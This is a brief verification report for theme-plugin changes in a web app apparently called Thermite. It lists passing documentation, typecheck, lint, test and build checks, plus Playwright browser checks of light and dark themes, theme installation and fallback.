- `node --experimental-strip-types scripts/generate-api-docs.mjs --check`: ok (`docs/reference/api-mcp-cli.md` up to date).
- `npm run check -- --all`: ok in 45.42s (`typecheck` 17 configs, `lint` 407 files / 0 errors, `check:public` 1030 files, `check:design` boundaries + token parity + portal sync, `test` 340/340 pass across 28 suites, `build:ui` ok).
- Live Playwright Chromium (`1440×900` & `390×844`, Light & Dark): verified manual Dark-on-Light-OS & Light-on-Dark-OS header separation (`--surface-header` vs `--card`) on Compute, Setup › Tokens, and Run › Attempts; 1-click **Install & apply** for Dracula (`#282a36` bg, `#bd93f9` primary, `#373a4c` surface-header), Slate, and High Contrast; raw HTML SSR `<link id="thermite-theme-css">` before `</head>` on `/` & `/docs` with zero-FOUC reload; automatic fallback to Thermite default with 0 theme/app 404s or console errors on `/` upon disabling the active theme plugin; `ProfileView` Appearance link; and `0px` horizontal overflow at both viewports.
